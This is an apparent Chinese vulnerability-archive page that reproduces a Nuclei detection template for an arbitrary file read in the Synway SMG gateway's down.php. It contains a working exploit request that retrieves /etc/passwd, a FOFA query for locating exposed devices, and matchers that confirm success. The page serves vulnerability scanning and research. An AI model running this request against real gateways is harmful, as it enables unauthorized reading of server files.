---
title: 'sanhui-smg-file-read: Synway SMG Gateway down.php - Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: ''
product: sanhui smg
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sanhui-smg-file-read.yaml
biupoc_url: https://poc.biu.life/ti/GfTujb86RitDXzbTvXk-03sgafJmugUEtiVzjRbVo6hYXVfiqYJvvyx0KOKxKKfYoRJmwXZFJXwciugKlRUTYv6x8SeJKkw-VW9KGeo3KyPAZUUXl5WX13CI
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sanhui-smg-file-read.yaml
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://github.com/SleepingBag945/dddd
- https://mygit.osfipin.com/release/121573780
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.10
- https://www.greynoise.io/resources/noiseletter-february-2026
---

# sanhui-smg-file-read: Synway SMG Gateway down.php - Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GfTujb86RitDXzbTvXk-03sgafJmugUEtiVzjRbVo6hYXVfiqYJvvyx0KOKxKKfYoRJmwXZFJXwciugKlRUTYv6x8SeJKkw-VW9KGeo3KyPAZUUXl5WX13CI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：sanhui smg
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is an arbitrary file reading vulnerability in the down.php file of Synway SMG gateway management software, through which an attacker can download any file from the server.

## PoC

```yaml
id: sanhui-smg-file-read

info:
  name: Synway SMG Gateway down.php - Arbitrary File Read
  author: SleepingBag945
  severity: high
  description: |
    There is an arbitrary file reading vulnerability in the down.php file of Synway SMG gateway management software, through which an attacker can download any file from the server.
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E4%B8%89%E6%B1%87SMG%20%E7%BD%91%E5%85%B3%E7%AE%A1%E7%90%86%E8%BD%AF%E4%BB%B6%20down.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
  metadata:
    verified: true
    max-request: 1
    fofa-query: body="text ml10 mr20" && title="网关管理软件"
  tags: sanhui-smg,lfi,gateway,intrusive,vuln

http:
  - raw:
      - |
        POST /down.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryfA9vzLuw6Gmtnmv2

        ------WebKitFormBoundaryfA9vzLuw6Gmtnmv2
        Content-Disposition: form-data; name="downfile"

        /etc/passwd
        ------WebKitFormBoundaryfA9vzLuw6Gmtnmv2
        Content-Disposition: form-data; name="down"

        下载
        ------WebKitFormBoundaryfA9vzLuw6Gmtnmv2
        Content-Disposition: form-data; name="runinfoupdate"

        ------WebKitFormBoundaryfA9vzLuw6Gmtnmv2--

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "root:.*:0:0:"

      - type: word
        part: header
        words:
          - "application/octet-stream"
          - "filename=passwd"
        condition: and

      - type: status
        status:
          - 200
# digest: 490a0046304402204b3dce13ab7c1bed8ed0f26c76bc2c8e27fc302574ebd5bebcda7bca624415500220185707860204052059ed03935d2b0f2d70f8643ee1422e3bd0b87ebf23b06fc3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_sanhui-smg-file-read-synway-smg-gateway-down-php-arbitrary-file-read.yaml`](../../pocs/2025/2025_sanhui-smg-file-read-synway-smg-gateway-down-php-arbitrary-file-read.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sanhui-smg-file-read.yaml
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://github.com/SleepingBag945/dddd
- https://mygit.osfipin.com/release/121573780
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.10
- https://www.greynoise.io/resources/noiseletter-february-2026
